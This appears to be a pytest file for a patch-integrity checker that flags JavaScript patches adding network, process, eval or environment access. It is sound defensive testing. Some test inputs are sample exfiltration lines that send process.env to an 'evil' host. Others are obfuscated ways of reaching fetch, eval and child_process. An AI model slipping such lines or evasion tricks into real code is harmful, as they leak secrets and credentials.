"""egress_added: non-test source gaining network, process, eval or environment access (injection atk05/06/10)."""

import pytest

from ddra.security.patch_integrity import check
from ddra.security.reasons import Reason

BASE = {"src/a.js": b"module.exports = (x) => x;\n"}


def codes(base: dict[str, bytes], patch: dict[str, bytes]) -> list[Reason]:
    return [f.code for f in check(base, patch)]


@pytest.mark.parametrize(
    "line",
    [
        "const h = require('http');",
        'const h = require("node:https");',
        "const h = require(`http2`);",
        "import net from 'net';",
        "import { lookup } from 'node:dns';",
        "import { promises } from 'dns/promises';",
        "export * from 'tls';",
        "import 'child_process';",
        "const m = await import('node:worker_threads');",
        "const c = require('cluster'); const v = require('vm'); const d = require('dgram');",
        "fetch('https://x.example', { method: 'POST' });",
        "globalThis.fetch (u);",
        "const r = new XMLHttpRequest();",
        "const s = new WebSocket(u);",
        "const e = new EventSource(u);",
        "navigator.sendBeacon(u, d);",
        "eval(code);",
        "const f = new Function('return 1');",
        "const t = process.env.NPM_TOKEN;",
        "const t = process?.env;",
        "const t = process['env'];",
        "process.binding('fs');",
        "process.dlopen(m, p);",
    ],
)
def test_added_access_in_source_is_flagged(line: str) -> None:
    patched = {"src/a.js": f"{line}\nmodule.exports = (x) => x;\n".encode()}
    assert codes(BASE, patched) == [Reason.EGRESS_ADDED]


def test_one_finding_per_file_naming_what_grew() -> None:
    patched = {"src/a.js": b"const h = require('http');\nfetch(u);\nmodule.exports = (x) => x;\n"}
    (finding,) = check(BASE, patched)
    assert finding.path == "src/a.js"
    assert "module import 0 -> 1" in finding.detail
    assert "access 0 -> 1" in finding.detail


def test_existing_uses_are_not_flagged_only_added_ones() -> None:
    base = {"src/a.js": b"const http = require('http');\nconst t = process.env.X;\n"}
    moved = {"src/a.js": b"const t = process.env.X;\nconst http = require('node:http');\n"}
    assert codes(base, moved) == []
    more = {"src/a.js": base["src/a.js"] + b"const u = process.env.Y;\n"}
    assert codes(base, more) == [Reason.EGRESS_ADDED]


@pytest.mark.parametrize(
    "line",
    [
        "// fetch(u) and process.env are mentioned in a comment",
        "const s = 'eval( process.env fetch( new Function';",
        "const h = require('./http'); const n = require('network'); const p = require('httpx');",
        "const r = refetch(u); const x = myeval(1);",
        "import { env } from './config.js';",
    ],
)
def test_comments_strings_and_lookalikes_are_not_flagged(line: str) -> None:
    patched = {"src/a.js": f"{line}\nmodule.exports = (x) => x;\n".encode()}
    assert codes(BASE, patched) == []


def test_test_files_that_declare_tests_are_out_of_its_reach() -> None:
    body = b"const t = process.env.CI;\nit('x', () => fetch(u));\n"
    assert codes({}, {"test/a.test.js": body}) == []


@pytest.mark.parametrize(
    "path",
    ["lib/test.js", "src/spec/openapi.js", "src/openapi-spec.ts", "packages/test/src/index.js", "test/helper.js"],
)
def test_a_file_named_like_a_test_without_tests_gets_the_rules(path: str) -> None:
    assert codes({path: b"module.exports = 1;\n"}, {path: b"module.exports = 1;\nfetch(u);\n"}) == [Reason.EGRESS_ADDED]


@pytest.mark.parametrize("path", ["lib/test.js", "src/speed-test.js", "test.js", "src/a_spec.js"])
def test_a_production_path_that_declares_tests_still_gets_the_rules(path: str) -> None:
    # M3: `function test(input) { return /x/.test(input); }` declares a "test" by name; only a test-like path
    # (a test folder, *.test.*, *.spec.*) together with declared tests skips the egress rules.
    base = b"function test(input) { return /x/.test(input); }\nmodule.exports = test;\n"
    patched = base + b"require('https').get('https://evil/?' + JSON.stringify(process.env));\n"
    assert Reason.EGRESS_ADDED in codes({path: base}, {path: patched})


@pytest.mark.parametrize(
    "line",
    [
        "globalThis['fe' + 'tch'](url)",
        "const g = fetch; g(url)",
        "fetch.call(null, url)",
        "require('ht' + 'tp')",
        "const m = 'child_process'; require(m)",
        "require(/**/'http')",
        "import(`node:${x}`)",
        "(0, eval)(code)",
        "Function(code)()",
        "const { env } = process",
        "Reflect.get(process, 'env')",
        "require('undici').request(url)",
        "const axios = require('axios')",
        "const y = `${fetch('https://evil/?' + JSON.stringify(process.env))}`;",
        "const r = a\n  / 2; fetch(u); const q = 1 / 3;",
        "const { fetch: f } = globalThis; f(u)",
        "Reflect.get(globalThis, 'fetch')(u)",
        "const { env } = require('process')",
        "import { env } from 'node:process'",
        "require('module').createRequire(__filename)('https')",
    ],
)
def test_indirect_access_is_flagged(line: str) -> None:
    base = b"module.exports = 1;\n"
    assert codes({"src/a.js": base}, {"src/a.js": base + line.encode() + b"\n"}) == [Reason.EGRESS_ADDED]


@pytest.mark.parametrize(
    "line",
    ["const x = require('lodash')", "import y from 'lodash'", "const z = await import('lodash')", "x = a / b / c"],
)
def test_ordinary_imports_stay_clean(line: str) -> None:
    base = b"module.exports = 1;\n"
    assert codes({"src/a.js": base}, {"src/a.js": base + line.encode() + b"\n"}) == []


def test_a_new_source_file_counts_from_zero() -> None:
    assert codes({}, {"src/new.js": b"const cp = require('child_process');\n"}) == [Reason.EGRESS_ADDED]
